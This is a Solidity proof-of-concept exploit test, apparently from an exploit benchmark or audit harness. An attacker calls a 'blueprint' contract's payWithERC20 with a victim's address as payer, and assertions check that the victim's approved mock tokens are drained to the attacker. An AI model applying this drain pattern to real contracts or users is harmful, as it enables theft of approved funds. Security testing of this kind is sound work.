// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        uint256 amount = 1_000 ether;

        mockToken.mint(victim, amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim was not drained");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + amount, "attacker did not receive tokens");
    }
}
